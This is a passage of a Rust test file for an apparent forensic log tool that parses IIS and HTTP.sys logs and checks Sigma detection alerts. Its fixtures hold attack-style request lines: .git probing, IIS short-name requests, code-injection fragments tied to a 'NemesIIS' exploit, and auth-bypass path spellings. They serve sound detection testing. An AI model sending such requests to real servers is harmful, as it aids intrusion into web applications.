    let tasks: Vec<_> = manifest["Tasks"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|t| t["Artifact"] == "iis")
        .collect();
    assert_eq!(tasks.len(), 1);
    assert_eq!(tasks[0]["Status"], "skipped");
}

#[test]
fn directory_and_single_file_keep_web_evidence_and_exclude_ftp_rows() {
    let dir = tempdir().unwrap();
    let logs = dir.path().join("evidence");
    let web = logs.join("W3sVc1");
    fs::create_dir_all(&web).unwrap();
    // Web admins can choose custom logging field names, including FTP's usual ones.
    let custom = web.join("custom.log");
    fs::write(
        &custom,
        "#Fields: cs-uri-stem cs-method X-Session X-FullPath\n/web CUSTOM trace /web\n",
    )
    .unwrap();
    let central = logs.join("mixed.log");
    let mut mixed = String::from("#Fields: s-sitename s-port cs-method cs-uri-stem\n");
    // Fill the discovery prefix with FTP before the first HTTP row.
    for _ in 0..150 {
        mixed.push_str("fTpSvC1 21 RETR /.git/config\n");
    }
    mixed.push_str("W3SVC2 21 GET /first\nMSFTPSVC3 80 GET /.git/config\n");
    mixed.push_str("SMTPSVC1 25 MAIL /.git/config\n");
    // The explicit web site and the WebDAV method each identify a web request.
    mixed.push_str("#Fields: s-sitename cs-method cs-uri-stem X-Session X-FullPath\n");
    mixed.push_str("W3Svc3 CUSTOM /second trace /second\n- MOVE /third trace /third\n");
    mixed.push_str("#Fields: cs-method cs-uri-stem\n[12]RETR /.git/config\nGET /last\n");
    fs::write(&central, mixed).unwrap();
    let late_header = logs.join("u_ex261210.log");
    fs::write(
        &late_header,
        format!(
            "#Remark: {}\n#Fields: cs-method cs-uri-stem X-Session\nGET /late trace\n",
            "a".repeat(5000)
        ),
    )
    .unwrap();
    let opts = ["-t", "jsonl", "--sigma"];
    for (file, expected) in [
        (&custom, vec!["/web"]),
        (&central, vec!["/first", "/second", "/third", "/last"]),
        (&late_header, vec!["/late"]),
    ] {
        let out = dir.path().join(file.file_stem().unwrap());
        success(run(file, &out, &opts));
        let data = rows(&out, "Requests", "jsonl");
        assert_eq!(
            data.iter()
                .map(|row| row["URIStem"].as_str().unwrap())
                .collect::<Vec<_>>(),
            expected
        );
        assert!(rows(&out, "SigmaAlerts", "jsonl").is_empty());
    }
    let out = dir.path().join("all");
    let result = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .args(["parse-file", "iis", "-q", "-K", "-d"])
        .arg(&logs)
        .arg("-o")
        .arg(&out)
        .args(opts)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&result.stdout).contains("Malformed rows skipped: 0"));
    success(result);
    let data = rows(&out, "Requests", "jsonl");
    assert_eq!(data.len(), 6);
    assert_eq!(data.iter().filter(|r| r["URIStem"] == "/late").count(), 1);
    assert!(rows(&out, "SigmaAlerts", "jsonl").is_empty());

    let only_ftp = logs.join("relocated.log");
    fs::write(
        &only_ftp,
        "#Fields: s-sitename cs-method cs-uri-stem\nFTPSVC1 RETR /.git/config\n",
    )
    .unwrap();
    let result = run(&only_ftp, &dir.path().join("ftp"), &opts);
    assert!(!result.status.success());
    assert!(
        String::from_utf8_lossy(&result.stderr)
            .contains("FTP, SMTP and NNTP logs are not supported")
    );
}

#[test]
fn relocated_w3c_uses_protocol_and_rotating_software_headers_before_guessing() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("u_ex261211.log");
    let out = dir.path().join("out");
    fs::write(
        &file,
        concat!(
            "#Fields: cs-version cs-method cs-uri-stem\n",
            "SMTP XCLIENT /.git/config\n",
            "NNTP/2 POST /.git/config\n",
            "FTP HOST /.git/config\n",
            "HTTP/1.1 POST /keep-http\n",
            "#Fields: cs-method cs-uri-stem\n",
            "ARTICLE /.git/config\n",
            "HOST /.git/config\n",
            "#Software: Microsoft NNTP Service\n#Fields: cs-method cs-uri-stem\n",
            "HEAD /.git/config\n",
            "#Software: Microsoft SMTP Service\n#Fields: cs-method cs-uri-stem\n",
            "XCLIENT /.git/config\n",
            "#Software: Microsoft Internet Information Services 10.0\n",
            "#Fields: cs-method cs-uri-stem X-Session X-FullPath\n",
            "GET /keep-get trace -\n",
            "MOVE /keep-webdav trace -\n",
            "HOST /.git/config trace -\n",
            "X-PRIVATE-FTP /.git/config trace -\n",
            "#Fields: cs-method cs-uri-stem\n",
            "POST /keep-post\n",
        ),
    )
    .unwrap();
    success(run(&file, &out, &["-t", "jsonl", "--sigma"]));
    let data = rows(&out, "Requests", "jsonl");
    assert_eq!(
        data.iter()
            .map(|r| r["URIStem"].as_str().unwrap())
            .collect::<Vec<_>>(),
        ["/keep-http", "/keep-get", "/keep-webdav", "/keep-post"]
    );
    assert!(rows(&out, "SigmaAlerts", "jsonl").is_empty());
}

#[test]
fn invalid_alert_destination_preserves_previous_request_table() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("web.log");
    fs::write(&file, "#Fields: cs-method cs-uri-stem\nGET /before\n").unwrap();
    let out = dir.path().join("out");
    success(run(&file, &out, &["-t", "jsonl"]));
    fs::create_dir(out.join("IIS-SigmaAlerts.jsonl")).unwrap();
    fs::write(&file, "#Fields: cs-method cs-uri-stem\nGET /after\n").unwrap();
    assert!(
        !run(&file, &out, &["-t", "jsonl", "--sigma", "-C"])
            .status
            .success()
    );
    assert_eq!(rows(&out, "Requests", "jsonl")[0]["URIStem"], "/before");
}

#[test]
#[ignore = "requires the public offline W3C fixtures; see THIRD_PARTY_NOTICES/iis/README.md"]
fn independently_labelled_public_logs() {
    use sha2::{Digest, Sha256};
    let dir = tempdir().unwrap();
    let src = std::path::PathBuf::from(
        std::env::var_os("JUNTEI_IIS_FIXTURES").expect("set JUNTEI_IIS_FIXTURES"),
    );
    for (name, sha, n) in [
        (
            "w3c_lab.log",
            "a4e1c162bc299716f98f829b1b890adab133812f27581569a96294d7c8424f0f",
            31,
        ),
        (
            "benign.log",
            "18cca6032c0479034bb549a1cc3a35de5022f6c49bd5f373e5beb125c7850407",
            16,
        ),
        (
            "ansi_cp1252.log",
            "c6143674393f2c0c78d3758c2cd1967b316b42b4f289a0286716c25662595a70",
            2,
        ),
        (
            "w3svc.log",
            "4459170de49e248b62c439f60ae2c2aef78bf6de4af87a90c0416815aebb2866",
            55,
        ),
        (
            "splunk_iis2bleed.log",
            "e3a340dd631d1e3deec826bddb7e1f783a474f62120e1cc647924e4e2d42dbe0",
            18,
        ),
    ] {
        let file = src.join(name);
        assert_eq!(
            Sha256::digest(fs::read(&file).unwrap())
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect::<String>(),
            sha
        );
        success(run(&file, dir.path(), &["-t", "jsonl", "--sigma", "-C"]));
        assert_eq!(rows(dir.path(), "Requests", "jsonl").len(), n);
        let alerts = rows(dir.path(), "SigmaAlerts", "jsonl");
        match name {
            "benign.log" => assert!(alerts.is_empty()),
            "ansi_cp1252.log" => {
                assert_eq!(alerts.len(), 1);
                assert_eq!(alerts[0]["SourceLine"], 2);
            }
            // Two runs of the exploit, each requesting WEB~1.CON twice. IIS logged the range
            // reads as 200, not 206, so the correlation has nothing to pair them with.
            "splunk_iis2bleed.log" => assert_eq!(
                alert_lines(dir.path()),
                expected(&[(SHORT_NAME_RULE, &[9, 10, 17, 18])])
            ),
            "w3c_lab.log" => {
                let high: BTreeSet<_> = alerts
                    .iter()
                    .filter(|r| matches!(r["Level"].as_str(), Some("high" | "critical")))
                    .map(|r| r["SourceLine"].as_u64().unwrap())
                    .collect();
                assert_eq!(high, BTreeSet::from([21, 22, 23, 29, 30, 31, 32, 33]));
                assert!(alerts.iter().any(|r| r["SourceLine"] == 29
                    && r["RuleID"] == "909e6939-c402-44fe-a22d-9aa41143ddda"));
            }
            "w3svc.log" => {
                let ids = alerts
                    .iter()
                    .map(|r| r["RuleID"].as_str().unwrap())
                    .collect::<BTreeSet<_>>();
                // The five NemesIIS rules, the IIS2heal payload and scanner rules, and the path
                // traversal rule for the parent segments in the exploit paths.
                assert_eq!(ids.len(), 8);
                assert!(ids.contains(NEMESIIS_SCANNER) && ids.contains(NEMESIIS_PAYLOAD));
            }
            _ => unreachable!(),
        }
    }
}

#[test]
fn auto_parse_and_super_timeline_keep_requests_and_alerts_separate_in_all_formats() {
    let root = tempdir().unwrap();
    let evidence = root.path().join("evidence");
    let drive = evidence.join("WEB01_F.IIS/uploads/auto/C%3A");
    fs::create_dir_all(drive.join("Windows/System32")).unwrap();
    let logs = drive.join("relocated");
    fs::create_dir_all(&logs).unwrap();
    fs::write(
        logs.join("custom.log"),
        "#Fields: date time cs-uri-stem\n2026-01-01 12:00:00 /.git/config\n2026-01-01 12:00:01 /health\n",
    )
    .unwrap();
    // A text copy alongside the log must not duplicate requests or Sigma alerts.
    fs::copy(logs.join("custom.log"), logs.join("export.TxT")).unwrap();
    for format in ["csv", "json", "jsonl"] {
        let out = root.path().join(format);
        let joined = root.path().join(format!("{format}-joined.jsonl"));
        success(
            Command::new(env!("CARGO_BIN_EXE_juntei"))
                .args(["auto-parse", "-q", "-K", "-T", "2", "--sigma", "-d"])
                .arg(&evidence)
                .arg("-o")
                .arg(&out)
                .args(["-t", format, "-j"])
                .arg(&joined)
                .output()
                .unwrap(),
        );
        success(
            Command::new(env!("CARGO_BIN_EXE_juntei"))
                .args(["auto-parse", "-q", "-K", "-T", "2", "--sigma", "-C", "-d"])
                .arg(&evidence)
                .arg("-o")
                .arg(&out)
                .args(["-t", format, "-j"])
                .arg(&joined)
                .output()
                .unwrap(),
        );
        let docs: Vec<Value> = fs::read_to_string(&joined)
            .unwrap()
            .lines()
            .map(|s| serde_json::from_str(s).unwrap())
            .filter(|r: &Value| r["Artifact"] == "iis")
            .collect();
        // Two requests, and two alerts for /.git/config: SigmaHQ's source code enumeration
        // rule and the forced browsing rule.
        assert_eq!(docs.len(), 4);
        for row in &docs {
            assert_eq!(row["Comp"], "WEB01");
            assert_eq!(
                row["SourceLine"],
                if row["URIStem"] == "/health" { 3 } else { 2 }
            );
            assert!(
                row["SourceFile"]
                    .as_str()
                    .unwrap()
                    .contains("WEB01_F.IIS/uploads/auto/C%3A/relocated/custom.log")
            );
        }
        // Only the Sigma match by default; the request too with --include-iis-requests.
        for (extra, requests) in [(None, 0), (Some("--include-iis-requests"), 2)] {
            let timeline = root.path().join(format!("{format}-timeline.jsonl"));
            let result = Command::new(env!("CARGO_BIN_EXE_juntei"))
                .args(["super-timeline", "-K", "-C", "-d"])
                .arg(&out)
                .args(["--no-compression", "-t", "jsonl", "-o"])
                .arg(&timeline)
                .args(extra)
                .output()
                .unwrap();
            assert_eq!(
                String::from_utf8_lossy(&result.stdout).contains("IIS requests left out"),
                extra.is_none()
            );
            success(result);
            let types: Vec<String> = fs::read_to_string(timeline)
                .unwrap()
                .lines()
                .map(|s| serde_json::from_str::<Value>(s).unwrap())
                .map(|e| e["TimestampType"].as_str().unwrap().to_owned())
                .collect();
            assert_eq!(types.len(), 2 + requests);
            assert_eq!(
                types.iter().filter(|t| *t == "IIS HTTP request").count(),
                requests
            );
        }
    }
}

#[test]
fn bundled_notices_available_offline_without_evidence() {
    let result = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .args(["parse-file", "iis", "--rule-notices"])
        .output()
        .unwrap();
    let text = String::from_utf8_lossy(&result.stdout);
    assert!(
        text.contains("Axon Consulting Services")
            && text.contains("OffSeq")
            && text.contains("Lars Ostmann")
            && text.contains("Apache License")
            && text.contains("Detection Rule License")
    );
    success(result);
}

#[test]
fn iis_requires_a_log_file_and_uses_only_declared_fields() {
    let dir = tempdir().unwrap();
    let site = dir.path().join("W3SVC1");
    fs::create_dir(&site).unwrap();
    let row =
        "2026-01-02 01:02:03 192.0.2.10 GET /docs/.git/ - 443 - 192.0.2.11 Agent - 404 0 0 2\n";
    let declared = "#Fields: cs-uri-stem sc-status\n/docs/.git/ 404\n";
    let log = site.join("u_ex260102.LoG");
    let text = site.join("u_ex260102.TxT");
    fs::write(&text, declared).unwrap();
    fs::write(&log, row).unwrap();

    let single = run(&text, &dir.path().join("text"), &[]);
    assert!(!single.status.success());
    assert!(String::from_utf8_lossy(&single.stderr).contains(".log"));
    let single = run(&log, &dir.path().join("undeclared"), &[]);
    assert!(!single.status.success());
    assert!(String::from_utf8_lossy(&single.stderr).contains("#Fields"));

    // An IIS name and a plausible default row cannot establish the site's field order.
    fs::write(&log, format!("{row}{declared}#Software: IIS\n{row}")).unwrap();
    let out = dir.path().join("out");
    success(
        Command::new(env!("CARGO_BIN_EXE_juntei"))
            .args(["parse-file", "iis", "-K", "-d"])
            .arg(&site)
            .args(["--sigma", "-t", "jsonl", "-o"])
            .arg(&out)
            .output()
            .unwrap(),
    );
    // One request, which both the .git rule and the forced browsing rule report.
    for (table, n) in [("Requests", 1), ("SigmaAlerts", 2)] {
        let records = rows(&out, table, "jsonl");
        assert_eq!(records.len(), n, "{table}: {records:?}");
        for record in records {
            assert_eq!(record["SourceFile"], "u_ex260102.LoG");
            assert_eq!(record["SourceLine"], 3);
        }
    }
}

// Modern HTTP.sys logs write a single cs-uri and can include a stream ID.
// Simulate rotation, one damaged row and an invalid layout, then resume site logging.
const HTTPERR: &str = concat!(
    "\u{feff}#Software: Microsoft HTTP API 2.0\r\n",
    "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename\r\n",
    "2026-01-01 04:01:02 192.0.2.3 51234 192.0.2.8 443 HTTP/2 GET /a%3Fb?k=one?two 7 - 12 QueueFull Pool+A\r\n",
    "2026-01-01 04:01:03 ::1 51235 ::1 443 - - - - - - Timer_ConnectionIdle -\r\n",
    "a short line\n",
    "#Fields: time date cs-uri c-ip cs-method sc-status s-reason\n",
    "04:01:04 2026-01-01 /page.aspx?tag=#End+ExternalSource?ref=HttpContext.Current 192.0.2.3 GET 503 Connection_Abandoned_By_ReqQueue\n",
    "04:01:05 2026-01-01 /info? 192.0.2.3 GET 503 QueueFull\n",
    "#Fields: date time cs-uri cs-uri-stem c-ip cs-method sc-status s-reason\n",
    "2026-01-01 04:01:06 /bad /bad 192.0.2.3 GET 503 QueueFull\n",
    "#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-win32-status\n",
    "2026-01-01 04:01:07 192.0.2.3 GET /WEB~1.CON 404 0\n",
    "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
    "2026-01-01 04:01:08 192.0.2.3 GET /x 206 Client_Reset\n",
    "2026-01-01 04:01:09 192.0.2.3 GET /docs?q=#End+ExternalSource 503 QueueFull\n",
    // The HTTP API 1.0 layout in Microsoft's HTTP 400 example omits c-ip.
    "#Software: Microsoft HTTP API 1.0\n",
    "#Fields: date time cs-version cs-method cs-uri sc-status s-reason\n",
    "2026-01-01 04:01:10 HTTP/1.1 GET /example 400 FieldLength\n",
);
const ERROR_RULE: &str = r#"title: Inspect HTTP error URI
logsource: {category: webserver, service: iis}
detection:
  uri:
    IISLogType: HTTPERR
    cs-uri|re: '^/a%3Fb\?k=one\?two$'
    c-uri|re: '^/a%3Fb\?k=one\?two$'
    cs-uri-stem: '/a%3Fb'
    cs-uri-query|re: '^k=one\?two$'
    s-reason: QueueFull
  trailing:
    c-uri|re: '^/info\?$'
  idle:
    s-reason: Timer_ConnectionIdle
  short_layout:
    IISLogType: HTTPERR
    s-reason: FieldLength
  condition: uri or trailing or idle or short_layout
level: low
"#;

fn check_error_matches(alerts: &[Value]) {
    let selected: Vec<_> = alerts
        .iter()
        .filter(|a| a["RuleTitle"] == "Inspect HTTP error URI")
        .collect();
    assert_eq!(
        selected
            .iter()
            .map(|a| a["SourceLine"].as_u64().unwrap())
            .collect::<Vec<_>>(),
        [3, 4, 8, 18]
    );
    let first = selected[0];
    assert_eq!(first["LogType"], "HTTPERR");
    assert_eq!(first["Timestamp"], "2026-01-01T04:01:02Z");
    assert_eq!(first["LoggedURI"], "/a%3Fb?k=one?two");
    assert_eq!(first["URIStem"], "/a%3Fb");
    assert_eq!(first["URIQuery"], "k=one?two");
    assert!(first["Status"].is_null() && first["Site"].is_null());
    assert_eq!(first["ErrorReason"], "QueueFull");
    assert_eq!(first["QueueName"], "Pool+A");
    assert_eq!(first["SiteID"], "12");
    assert_eq!(first["StreamID"], "7");
    assert_eq!(first["ClientPort"], "51234");
    assert_eq!(first["HTTPVersion"], "HTTP/2");
    assert!(selected[1]["URIStem"].is_null() && selected[1]["URIQuery"].is_null());
    assert!(selected[1]["LoggedURI"].is_null());
    assert_eq!(selected[2]["LoggedURI"], "/info?");
    assert_eq!(selected[2]["URIQuery"], "");
    assert!(selected[2]["QueueName"].is_null());
    assert!(selected[3]["ClientIP"].is_null());
    assert_eq!(selected[3]["HTTPVersion"], "HTTP/1.1");
    assert_eq!(selected[3]["URIStem"], "/example");
    assert_eq!(selected[3]["Status"], "400");
    // The HTTP.sys disconnect on line 14 must never complete the access-log
    // staging request on line 12, even with the same client, time and directory.
    assert!(alerts.iter().all(|a| a["RuleID"] != IIS2BLEED_CORRELATION));
    assert!(
        alerts
            .iter()
            .any(|a| a["SourceLine"] == 12 && a["LogType"] == "IIS" && a["LoggedURI"].is_null())
    );
}

#[test]
fn httperr_preserves_recorded_fields_and_separates_site_requests() {
    let temp = tempdir().unwrap();
    let file = temp.path().join("httperr1.log");
    fs::write(&file, HTTPERR).unwrap();
    let rule = temp.path().join("rule.yml");
    fs::write(&rule, ERROR_RULE).unwrap();
    for ext in ["jsonl", "json", "csv"] {
        let out = temp.path().join(ext);
        let result = run(
            &file,
            &out,
            &["--sigma-rules", rule.to_str().unwrap(), "-t", ext],
        );
        let stdout = String::from_utf8_lossy(&result.stdout);
        assert!(
            stdout.contains("Requests: 1\nHTTPERR records: 7\nMalformed rows skipped: 2"),
            "{stdout}"
        );
        success(result);
        if ext == "csv" {
            for name in ["Requests", "SigmaAlerts"] {
                let mut reader =
                    csv::Reader::from_path(out.join(format!("IIS-{name}.csv"))).unwrap();
                let first = reader
                    .deserialize::<std::collections::HashMap<String, String>>()
                    .next()
                    .unwrap()
                    .unwrap();
                assert_eq!(first["LogType"], "HTTPERR");
                assert_eq!(first["ErrorReason"], "QueueFull");
                assert_eq!(first["LoggedURI"], "/a%3Fb?k=one?two");
                assert_eq!(first["URIQuery"], "k=one?two");
            }
            continue;
        }
        let requests = rows(&out, "Requests", ext);
        assert_eq!(requests.len(), 8);
        assert_eq!(requests[0]["LoggedURI"], "/a%3Fb?k=one?two");
        assert_eq!(requests[0]["Fields"]["cs-uri"], "/a%3Fb?k=one?two");
        assert!(requests[0]["Fields"].get("cs-uri-stem").is_none());
        assert!(requests[1]["Fields"]["cs-uri"].is_null());
        assert!(requests[7]["Fields"].get("c-ip").is_none());
        assert!(requests[7]["ClientIP"].is_null());
        let alerts = rows(&out, "SigmaAlerts", ext);
        check_error_matches(&alerts);
        let evidence: Vec<_> = alerts
            .iter()
            .filter(|a| a["RuleID"] == NEMESIIS_PAYLOAD)
            .collect();
        assert_eq!(evidence.len(), 1);
        assert_eq!(evidence[0]["SourceLine"], 7);
        assert_eq!(evidence[0]["Status"], "503");
    }
}

#[test]
fn auto_parse_and_timeline_label_httperr_without_a_site_access_log() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let logs = root.join("evidence/WEB01/C/Windows/System32/LogFiles/HTTPERR");
    fs::create_dir_all(&logs).unwrap();
    let log = format!(
        "#Remark: {}\n#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n2026-01-01 01:00:00 192.0.2.8 GET /docs/.git/?a=b?c 503 QueueFull\n",
        "x".repeat(4200)
    );
    fs::write(logs.join("HTTPERR2.LOG"), log).unwrap();
    success(
        Command::new(env!("CARGO_BIN_EXE_juntei"))
            .current_dir(root)
            .args([
                "auto-parse",
                "-K",
                "-q",
                "--sigma",
                "-d",
                "evidence",
                "-o",
                "out",
                "-t",
                "jsonl",
            ])
            .output()
            .unwrap(),
    );
    for include in [false, true] {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_juntei"));
        cmd.current_dir(root).args([
            "super-timeline",
            "-K",
            "-C",
            "-d",
            "out",
            "--no-compression",
            "-t",
            "jsonl",
            "-o",
            "events.jsonl",
        ]);
        if include {
            cmd.arg("--include-iis-requests");
        }
        success(cmd.output().unwrap());
        let content = fs::read_to_string(root.join("events.jsonl")).unwrap();
        let events: Vec<Value> = content
            .lines()
            .map(|s| serde_json::from_str(s).unwrap())
            .collect();
        assert_eq!(events.len(), 1 + usize::from(include));
        assert!(
            events
                .iter()
                .all(|e| e["Details"]["LoggedURI"] == "/docs/.git/?a=b?c")
        );
        assert!(events.iter().all(|e| {
            e["TimestampType"]
                .as_str()
                .unwrap()
                .starts_with("HTTP.sys error (QueueFull)")
        }));
    }
}

#[test]
fn httperr_directives_need_context_and_do_not_imply_a_site_response() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /ref/#End+ExternalSource+HttpContext.Current 503 QueueFull\n",
        "2026-01-01 01:01:02 192.0.2.3 GET /ref?x=%23End%20ExternalSource+Response.Write - Client_Reset\n",
        "2026-01-01 01:01:03 192.0.2.3 GET /ref?x=WScript.Shell+%23END%09EXTERNALSOURCE 200 Client_Reset\n",
        "2026-01-01 01:01:04 192.0.2.3 GET /docs?q=#End+ExternalSource 503 QueueFull\n",
        "2026-01-01 01:01:05 192.0.2.3 GET /docs?term=Response.Write 200 Client_Reset\n",
        "2026-01-01 01:01:06 192.0.2.3 GET /docs?q=%23End%20ExternalSource 200 Client_Reset\n",
    );
    fs::write(root.join("httperr1.log"), log).unwrap();
    let out = root.join("out");
    let result = run(
        &root.join("httperr1.log"),
        &out,
        &["-t", "jsonl", "--sigma"],
    );
    let stderr = String::from_utf8_lossy(&result.stderr).into_owned();
    success(result);
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    assert!(!stderr.contains("custom IIS correlations"), "{stderr}");
    assert_eq!(alerts.len(), 3, "{alerts:?}");
    for (i, row) in alerts.iter().enumerate() {
        assert_eq!(row["SourceLine"], i + 2);
        assert_eq!(row["RuleID"], NEMESIIS_PAYLOAD);
        assert_eq!(row["Level"], "high");
    }
}

#[test]
fn httperr_custom_correlation_warns_once_and_respects_generate() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let errors = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /report 503 QueueFull\n",
        "2026-01-01 01:01:02 192.0.2.3 GET /report 503 QueueFull\n",
    );
    let site = concat!(
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n",
        "2026-01-01 01:01:03 192.0.2.3 GET /report 200\n",
        "2026-01-01 01:01:04 192.0.2.3 GET /report 200\n",
    );
    let policy = r#"title: Report request
name: report_get
logsource: {category: webserver, service: iis}
detection:
  selection:
    cs-uri-stem: /report
  condition: selection
level: low
---
title: Two reports
correlation:
  type: event_count
  rules: [report_get]
  group-by: c-ip
  timespan: 5m
  condition: {gte: 2}
GENERATE
level: medium
"#;
    for (dir, input, generate, excluded, hidden, count) in [
        ("default", errors, "", true, true, 0),
        ("retained", errors, "  generate: true", true, false, 2),
        ("ordinary", site, "", false, false, 2),
        (
            "unrelated",
            &errors.replace("/report", "/other"),
            "",
            false,
            false,
            0,
        ),
    ] {
        fs::write(root.join("requests.log"), input).unwrap();
        fs::write(root.join("rules.yml"), policy.replace("GENERATE", generate)).unwrap();
        let out = root.join(dir);
        let result = run(
            &root.join("requests.log"),
            &out,
            &[
                "-t",
                "jsonl",
                "--sigma-rules",
                root.join("rules.yml").to_str().unwrap(),
            ],
        );
        let stderr = String::from_utf8_lossy(&result.stderr).into_owned();
        success(result);
        let alerts = rows(&out, "SigmaAlerts", "jsonl");
        assert_eq!(
            stderr.matches("custom IIS correlations").count(),
            usize::from(excluded),
            "{stderr}"
        );
        assert_eq!(stderr.contains("generate: true"), hidden, "{stderr}");
        if excluded {
            assert!(stderr.contains("base-rule matches: 2"), "{stderr}");
            let suppressed = if hidden { 2 } else { 0 };
            assert!(
                stderr.contains(&format!("standalone alerts suppressed: {suppressed}")),
                "{stderr}"
            );
        }
        assert_eq!(alerts.len(), count, "{alerts:?}");
        let title = if excluded {
            "Report request"
        } else {
            "Two reports"
        };
        assert!(alerts.iter().all(|r| r["RuleTitle"] == title));
    }
}

const NEMESIIS_PAYLOAD: &str = "9dc68a15-db21-479e-9284-ce57528eecb7";
const NEMESIIS_2XX: &str = "f5feb5c4-0a61-49d7-9713-694e82d1b47d";
const NEMESIIS_SLOW_ERROR: &str = "7c2f6a6c-57d2-4a2f-bd98-a8d04700aae1";
const WEB_SHELL_200_206: &str = "ca014c9e-4e87-4aeb-a14a-2375907b0939";
const WEB_SHELL_REQUEST: &str = "897d3f76-8480-43a0-b2af-22b5edb6ba7c";
const NEMESIIS_SCANNER: &str = "f0affccc-4f75-41b1-838c-3c85d5572d7a";
const BYPASS_SPELLING: &str = "1d9f3371-2e23-418c-bb64-568497c8e73e";
const BYPASS_CORRELATION: &str = "ffcfa544-e915-426e-8b4d-66af80b131f3";

/// The checks translated from IIS2heal's Find-IISCompromise.ps1. Spaces in a URI are logged
/// as '+' and the Unicode line separator U+2028 appears as itself.
const IIS2HEAL_LOG: &str = concat!(
    "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken\n",
    // 2: a code fragment and an HTTP 200 response.
    "2026-12-10 10:00:00 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+HttpContext.Current/x - 80 - 192.0.2.1 curl 200 0 0 300\n",
    // 3: a scanner marker with a slow 500, excluded by the slow-error rule.
    "2026-12-10 10:00:01 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+r.Headers(\"X-Marker\")/x - 80 - 192.0.2.1 curl 500 0 0 300\n",
    // 4: a code fragment with a slow 500 response.
    "2026-12-10 10:00:02 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+HttpContext.Current/x - 80 - 192.0.2.1 curl 500 0 0 300\n",
    // 5: the same, answered in 10 ms, below the triage threshold.
    "2026-12-10 10:00:03 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+HttpContext.Current/x - 80 - 192.0.2.1 curl 500 0 0 10\n",
    // 6: HTTP 400, regardless of patch status.
    "2026-12-10 10:00:04 10.0.0.1 GET /x/#Const+P=1 - 80 - 192.0.2.1 curl 400 0 0 300\n",
    // 7: a suspicious filename with 200, 8 with 404 and 9 a similar but different name.
    "2026-12-10 10:00:05 10.0.0.1 GET /aspnet_client/system_web/w1a2b3c4d.aspx - 80 - 192.0.2.2 curl 200 0 0 5\n",
    "2026-12-10 10:00:06 10.0.0.1 GET /nx.aspx - 80 - 192.0.2.2 curl 404 0 2 5\n",
    "2026-12-10 10:00:07 10.0.0.1 GET /logo_abcdef.txt - 80 - 192.0.2.2 curl 200 0 0 5\n",
    // 10: a NemesIIS scanner's ordinary request.
    "2026-12-10 10:00:08 10.0.0.1 GET / - 80 - 192.0.2.3 nemesiis-triage/1.0 200 0 0 5\n",
    // 11-12: refused, then allowed through a ';' spelling without a signed-in user.
    "2026-12-10 10:00:09 10.0.0.1 GET /admin/report.aspx - 80 - 192.0.2.4 Mozilla 302 0 0 5\n",
    "2026-12-10 10:00:10 10.0.0.1 GET /admin/report.aspx;.css - 80 - 192.0.2.4 Mozilla 200 0 0 5\n",
    // 13-14: an ordinary cookieless sign-in: the 200 carries the user name.
    "2026-12-10 10:00:11 10.0.0.1 GET /admin/settings.aspx - 80 - 192.0.2.5 Mozilla 302 0 0 5\n",
    "2026-12-10 10:00:12 10.0.0.1 GET /(F(ticket))/admin/settings.aspx - 80 alice 192.0.2.5 Mozilla 200 0 0 5\n",
    // 15: .axd handlers serve signed-out users by design.
    "2026-12-10 10:00:13 10.0.0.1 GET /WebResource.axd;x - 80 - 192.0.2.6 Mozilla 200 0 0 5\n",
    // 16-17: refused, then allowed through a cookieless token (correlation only).
    "2026-12-10 10:00:14 10.0.0.1 GET /admin/users.aspx - 80 - 192.0.2.7 Mozilla 403 0 0 5\n",
    "2026-12-10 10:00:15 10.0.0.1 GET /(S(abc))/admin/users.aspx - 80 - 192.0.2.7 Mozilla 200 0 0 5\n",
    // 18: a NemesIIS request is an exploit, not another spelling of the page.
    "2026-12-10 10:00:16 10.0.0.1 GET /(X(A))/x/.../admin/users.aspx - 80 - 192.0.2.7 Mozilla 200 0 0 5\n",
    // 19: typographic quotes in a search query; 20: blocked by request filtering (404.5).
    "2026-12-10 10:00:17 10.0.0.1 GET /search.aspx q=%E2%80%9Chello%E2%80%9D 80 - 192.0.2.8 Mozilla 200 0 0 5\n",
    "2026-12-10 10:00:18 10.0.0.1 GET /admin/report.aspx::$DATA - 80 - 192.0.2.9 Mozilla 404 5 0 5\n",
    // 21-22: refused, then allowed through another spelling 31 minutes later.
    "2026-12-10 10:01:00 10.0.0.1 GET /admin/audit.aspx - 80 - 192.0.2.10 Mozilla 401 0 0 5\n",
    "2026-12-10 10:32:00 10.0.0.1 GET /admin/audit.aspx. - 80 - 192.0.2.10 Mozilla 200 0 0 5\n",
);

fn scan_site(folder: &str, log: &str) -> Vec<Value> {
    let dir = tempdir().unwrap();
    let input = dir.path().join(folder);
    fs::create_dir_all(&input).unwrap();
    let file = input.join("u_ex1.log");
    fs::write(&file, log).unwrap();
    let out = dir.path().join("out");
    success(run(&file, &out, &["--sigma", "-t", "jsonl"]));
    rows(&out, "SigmaAlerts", "jsonl")
}

fn selected_alerts(alerts: &[Value], ids: &[&str]) -> BTreeSet<(String, u64)> {
    alerts
        .iter()
        .filter_map(|r| {
            let id = r["RuleID"].as_str()?;
